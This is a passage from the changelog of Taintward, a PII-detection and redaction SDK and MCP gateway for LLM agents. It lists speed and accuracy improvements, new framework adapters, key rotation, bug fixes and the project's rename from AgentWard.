  they copied the whole text for every hit, which took 1.5 s on 1 MB with
  17,000 hits. Same output.

- The gateway is about 10 times faster on JSON results (10 KB: about 0.5 s
  to 36 ms; 100 KB: 2 to 3 s to about 0.2 s; 1 MB: 2.1 s, where before it
  either masked the result whole or, with the size limit off, took 31 s).
  Each value is now detected once per call: masking for the agent and for
  the span reuse what the scan found, where before the gateway detected
  arguments and results three times each. Payloads under 8,000 characters
  are handled on the event loop instead of a worker thread: a small call
  adds about 0.7 ms instead of 1.0 ms.

- `loadtest/sdk_throughput.py --fresh` sends new values on every call, so
  the detection cache does not hide the cost. The SDK and gateway numbers
  in the scaling page are measured again with the current code.

- `taintward.sdk` loads `detect`, `instrumentation` and `taint` on first use,
  and `ToolPolicy` lives in `taintward.sdk.destinations` (still importable
  from `taintward.sdk.integrations`), so the control plane and the audit
  do not load the detectors.

- A place name with nothing else sensitive in the same value ("I flew to
  Berlin") no longer counts as PII. Next to a name, id, phone number or
  email it still does, and street addresses always do. On outside
  documents this took false alarms from 62% to 44%. `TAINTWARD_LOCATION_ALONE=1`
  or `detect.set_location_alone(True)` brings the old rule back.
- Fewer false name hits: greeting and form label words ("Bitte",
  "Numéro"), template slots (`[City]`), words that are also written in lower
  case in the same text ("Policy" ... "policy"), spaCy stop words
  ("Unsere", "Estoy") and hits that start with a pronoun ("Meine Gedichte")
  are dropped. False alarms on short outside texts went from 26% to 15%.
- A UK NHS number is only flagged with its context word nearby: on outside
  data the ten-digit check fired mostly on phone numbers.
- More US street types from the USPS list (Junction, Creek, Crossing, ...).
- An id found after an id word wins over a phone number guess on the same
  characters, and gives way to a recognizer that knows the exact format.
- The LiteLLM proxy guardrail sends placeholders for streaming requests too
  (it used to send masks, because it could not restore a stream).
- LlamaIndex and Google ADK streams go through the same restorer, so a
  placeholder split across two deltas is restored in the deltas too, not
  only in the final text. Their chunks are restored copies, and the span
  records the placeholder version of the streamed answer.
- Pydantic AI `request_stream` keeps its span in a private context, so it
  no longer logs "Failed to detach context" when Pydantic AI ends the stream
  in another task.

### Fixed

- A masked or redacted number in a JSON document (`{"ssn": 536228491}`)
  became `{"ssn": [PII]}`, which is not JSON. It is now quoted
  (`{"ssn": "[PII]"}`); a reversible token that is itself a number, as for
  `internal`, stays a number. Digits inside a string are not touched.

- OpenAI and Anthropic `with_raw_response` / `with_streaming_response`:
  what `parse()` returns is restored now. It kept the placeholders; only
  the request was protected. The raw `text` / `json()` keep them.
- OpenAI `client.uploads.create(purpose="batch")` on a protected client is
  refused with a pointer to `files.create`: a file sent in parts cannot be
  masked as a whole, and the parts used to go out raw.
- AI SDK middleware: text the stream restorer still held back was lost
  when a stream had no `text-end` (or `reasoning-end`, `tool-input-end`)
  part. It is now emitted before `finish`, or when the stream ends.
- `record_violations()` in `taintward.evidence.recorder` needs `service`.
  It defaulted to the demo's `taintward-hr-bot`, like the CLIs did before.
- Helm chart: `gateway.config` has no upstreams by default. It used to run
  the example HR server; the chart now refuses to install the gateway
  until `gateway.config.upstreams` lists your MCP servers.
  `examples/values-gateway-kind.yaml` keeps the HR server.
- A guard test for detection on digit-heavy text (100 KB in under 1.2 s;
  it took 2.5 to 4 s before the phone matcher only looked near phone
  words).
- TypeScript `StreamRestorer`: a double bracket form (`{{PERSON_1}}`,
  `[[PERSON_1]]`) cut between its two closing brackets was restored too
  early and left a stray bracket. In streamed tool call arguments, the
  check for link addresses (gap G1) now looks only at the JSON string the
  placeholder is in, so a link in another argument no longer keeps a
  placeholder unrestored.
- Gateway `RedisSessionStore`: `exists()` and `delete()` on a store that
  is not open raised `AttributeError` instead of `SessionStoreError`, so
  the gateway did not answer 503 and the session cleanup after a failed
  request raised.

### Fixed

- `allow: to` (one name instead of a list) in a tool policy means the
  argument `to`, not the letters `t` and `o`.
- `TAINTWARD_RESTORE_IN_URLS` accepts the same on/off words as every other
  flag (`on`, `off`, ...).
- `taintward-gateway` prints one clear line for a missing, unreadable or
  invalid config instead of a traceback, and reports its real version.
- A policy from the control plane that the SDK cannot read no longer stops
  the background refresh.
- `frameworks=eu_ai_act` is accepted for `eu-ai-act`.
- `taintward-keys rotate` prints the right `retire` command for a ring in
  Vault KV.
- Checkpoint verification reports a malformed shard entry instead of
  stopping with an error.
- `taintward-evidence record` into a single-file log now uses
  `--clickhouse-url`, `--clickhouse-container`, the user and password
  flags and every `--service` (it used `docker exec` and the first service
  only), and records calls flagged by the SDK as well as by the collector,
  the same as with `--evidence-dir`. `--checkpoint` without
  `--evidence-dir` is an error instead of being ignored.
- `taintward-evidence`, `taintward-report`, `taintward-audit` and
  `taintward-fix` print one `error:` line for a trace source that cannot
  be reached, a bad `--since`, a missing file or a file that does not
  parse, instead of a traceback.
- The compliance table in a report said "verification failed" for an
  evidence log that was not checked (no `--public-key`, or a single-file
  log). It now says "not verified in this report".
- `taintward-fix` finds calls made on a client object
  (`client.chat.completions.create`, `client.responses.create`,
  `client.messages.create`, also `.parse`, `.stream` and
  `.embeddings.create`); it only knew names with `openai` or `anthropic`
  in them. A client wrapped with `protect_openai` or `protect_anthropic`
  in the same file is not reported. The suggested fix uses the current
  names.
- `taintward-audit --tools` reads a saved JSON-RPC response
  (`{"result": {"tools": [...]}}`); it used to find no tools in it.
- Detection is much faster on text full of numbers. The phone matcher ran
  over the whole value although its hits only count next to a phone word
  or under a phone key; it now runs only on those parts. 80 KB of spaced
  digits went from 1.9 s to 0.17 s, 500 KB from 12 s to 1 s. The
  detections are the same (checked on 10,000 texts).
- LlamaIndex: a protected model took its messages by position only, but
  LlamaIndex's tool-calling helpers and `FunctionAgent` pass them by name
  (`astream_chat(messages=...)`). The call raised `TypeError`, so the
  `FunctionAgent` example in the docs did not run with a real model.
- `constraints.txt` pinned a `python-dateutil` version that the pinned
  `boto3` does not accept, so the `aws` extra could not be installed with
  the pins.
- Presidio 2.2.366 reports UUIDs as a new `UUID` type, which counted as
  PII, so record and trace ids were redacted and benchmark precision fell
  from 1.00 to 0.96. `UUID` is now in the default ignored set (turn it back
  on with `TAINTWARD_PII_EXTRA_TYPES=UUID`).
- Pinned versions with known vulnerabilities were raised: `cryptography`
  50.0.2, `pyasn1` 0.6.5, OpenTelemetry 1.45.2, `presidio-anonymizer`
  2.2.366, and in the adapter set also `filelock`, `oauthlib`, `starlette`
  and `google-adk` (now 2.x; no 1.x release works with the fixed
  `starlette` and OpenTelemetry). The TypeScript package's build tool
  `esbuild` is 0.28.2 (dev only). `chromadb`, pulled in by CrewAI in the
  adapter set only, has open advisories with no fixed release yet.
- `collector/config.yaml` pointed at a policy path on one developer
  machine; it is relative now (run the collector from `collector/`).
- The demo's `--llm real --provider anthropic` called OpenAI. The option is
  gone; the real path is OpenAI only and says so.
- The demo image runs as a user without root. The chart's install notes
  show the control plane address. CI builds the three Docker images on
  every change and checks all three copies of the policy file.
- `taintward-report` and `taintward-evidence record` no longer fall back
  to the demo service name `taintward-hr-bot`. `--source jaeger` without
  `--service` is an error, and ClickHouse or OTLP files without
  `--service` read every service.

### Release

- The collector and gateway images and the Helm chart are now published to
  `ghcr.io/dcchoudhury15/taintward` by the GitHub release workflow. The
  chart and the Kubernetes guide pointed at a registry that was never
  filled, so `helm install` could not pull its images. The unused GitLab
  pipeline files are removed. Images and chart are not signed.

## 0.3.0

### Added

- Adapters for CrewAI (`wrap_crewai_tools`, `protect_crewai_llm`),
  LlamaIndex (`wrap_llamaindex_tools`, `protect_llamaindex_llm`), Pydantic AI
  (`wrap_pydantic_ai_tools`, `wrap_pydantic_ai_toolset`,
  `protect_pydantic_ai_model`), Google ADK (`wrap_adk_tools`,
  `protect_adk_model`) and LiteLLM (`protect_litellm` for the SDK,
  `TaintwardGuardrail` for the proxy). Same gate as the other adapters:
  tools get what their destination allows, the model gets placeholders and
  its answer is restored. Extras `crewai`, `llamaindex`, `pydantic-ai`,
  `google-adk`, `litellm`; tests run each framework's own agent loop with a
  scripted model, in a new `adapter-tests` CI job pinned by
  `constraints-adapters.txt`.
- Key rings and rotation (`taintward/sdk/keys.py`, `docs/key-management.md`):
  `TAINTWARD_KEYS` loads FPE and vault keys from a JSON file or HashiCorp
  Vault KV, with keys optionally wrapped by AWS KMS, GCP KMS or Vault
  Transit. Vault rows now name the key that sealed them; old rows still
  open. New `taintward-keys` command: `rotate`, `reseal` (re-encrypt vault
  rows under the active key, SQLite, Postgres and Redis), `retire`,
  `generate`, `show`. Erasure finds rows under every key in the ring.
  New extras `aws` and `gcp`. Tested against real Vault and LocalStack.
- TypeScript SDK in `packages/taintward-js` (npm name `taintward`):
  `taintwardMiddleware()` for the Vercel AI SDK sends placeholders to the
  model and restores real values in text, reasoning and tool call
  arguments, also when streamed. Same detector rules as Python (checked
  case by case against it), tolerant restore of rewritten placeholders,
  the placeholder instruction line and strict mode. No name detection.

- `docs/threat-model.md`: trust boundaries, assets, what is prevented,
  detected or not handled for each attacker, known detection bypasses,
  STRIDE per component, 11 open gaps (G1 to G11) and a deployment hardening
  checklist. Every claim points to the code and test behind it.
- `bench/external/`: detection measured on two public labeled PII datasets
  (ai4privacy, gretel finance multilingual). Results in
  `bench/results/external_*` show value shapes only, never dataset text.
  Summary in "Results on outside data" in `docs/benchmark.md`.
- Documentation site (mkdocs-material, `mkdocs.yml`): concepts, guides,
  recipes, configuration, span attribute, command line and Python API
  reference, operations and security pages. `mkdocs build --strict` runs in
  CI, and `.github/workflows/docs.yml` publishes it to GitHub Pages from
  main.

### Changed

- The README is shorter, with the key numbers at the top.

- README and SECURITY.md say that the 0% false alarm and 0.94 recall numbers
  are from the synthetic benchmark, and link the outside-data results and
  the threat model.
- Links on the site, quickstart, SECURITY.md and CONTRIBUTING.md point to
  the GitHub repo. Security reports go to GitHub private advisories, with the
  GitLab confidential issue as a fallback.

## 0.2.0

First release under the name Taintward. The project was called AgentWard
before; the PyPI name `agentward` belongs to another company, so everything
was renamed.

### Renamed

- One Python package, `taintward`, holds `sdk`, `core`, `evidence`,
  `fix_suggester` and `gateway`. `import taintward as tw` gives the
  integrations API: `tw.init`, `tw.run`, `tw.wrap_langchain_tools`,
  `tw.protect_langchain_model`, `tw.wrap_function_tools`, `tw.protect_openai`,
  `tw.protect_anthropic`, `tw.restore`, `tw.health`.
- PyPI name `taintward`. Commands: `taintward-report`, `taintward-gateway`,
  `taintward-evidence`, `taintward-fix`.
- Environment variables `AGENTWARD_*` are now `TAINTWARD_*`.
- Span attributes `agentward.*` are now `taintward.*` in the SDK, the
  gateway, the collector processor, the Rego package (`package taintward`),
  the report, the dashboards and the Helm chart.
- Go module `github.com/DCchoudhury15/taintward/...`, collector binary and
  images `taintward-collector`, `taintward-gateway`, `taintward-demo`.
- Helm chart in `deploy/helm/taintward`. The gateway Dockerfile moved to
  `deploy/gateway.Dockerfile`.
- There are no compatibility aliases for the old names.

### Added

- Packaging: every runtime package ships; extras `mcp`, `langchain`,
  `openai-agents`, `llm`, `postgres`, `redis`. CI for GitLab and GitHub.
- FF1 format-preserving encryption, checked against the NIST sample vectors.
- Token vault with AES-256-GCM encryption at rest: memory, SQLite, Postgres
  and Redis backends, with per-subject erasure for GDPR.
- MCP gateway over stdio and HTTP (`--listen`) with redact, block and audit
  modes per tool, and Redis session storage for several replicas.
- Framework adapters for LangChain, LangGraph, the OpenAI Agents SDK and the
  OpenAI and Anthropic clients.
- Placeholders for the LLM: the model gets `<PERSON_1>`, `<SSN_1>` and the
  caller gets the real values back.
- Compliance report (`taintward-report`), a sharded evidence log with
  Ed25519 signed checkpoints, RFC 9162 inclusion and consistency proofs, and
  repair after a crash.
- Docker compose quickstart with Jaeger, a Helm chart (tested on kind) and
  load tests for the collector, the SDK and the gateway.
- Detection health: `tw.health()` reports `full`, `regex_only` or `broken`.
- `TAINTWARD_FAIL_CLOSED=1`: refuse calls to non-internal sinks while
  detection is degraded (SDK and gateway).
- `taintward.args_redacted` span attribute: the stored tool arguments are
  already redacted, so the collector keeps them (and their reversible
  tokens) as they are.
- `taintward.taint.source_span` now names the span that first found the
  data, and the source span rides in baggage.

### Changed

- Detection is much faster: a wrapped 1 KB tool call went from 518 ms to
  8.4 ms (p50), and false alarms on clean payloads went from 48% to 0% on
  the benchmark. See `docs/benchmark.md`.
- Collector processor: fails closed, scans all span data, has more secret
  patterns and caches policy decisions.
- If spaCy or Presidio fail to load, detection logs one ERROR and falls back
  to regex-only detection instead of finding nothing.
- Run state (`begin_run` / `end_run`, `tw.run`) lives in context variables:
  runs in concurrent asyncio tasks no longer mix, and nested runs work.

### Fixed

- Numbers and other non-string values (an SSN stored as an int, an object
  whose `str()` holds an SSN) reached tools and spans raw. They are now
  checked in their string form and redacted.
- Dict keys were never scanned. They are now scanned and redacted, and
  redacted keys are kept unique.
- namedtuples became plain tuples, and masking one raised an error. They
  keep their type now; sets, frozensets and dict subclasses too.
- `AGENTWARD_DRY_RUN=0` turned dry run on. All on/off settings now use one
  parser: on for `1`, `true`, `yes`, `on`, off for `0`, `false`, `no`, `off`.
- Taint from a wrapped tool called inside another wrapped tool could be
  lost, so a later external call recorded no violation.
- A tool that raised recorded no violation, and the exception message
  reached the span raw. The violation is recorded now and the exception
  message and stack trace are masked.
- The Helm chart shipped an older copy of the Rego policy.
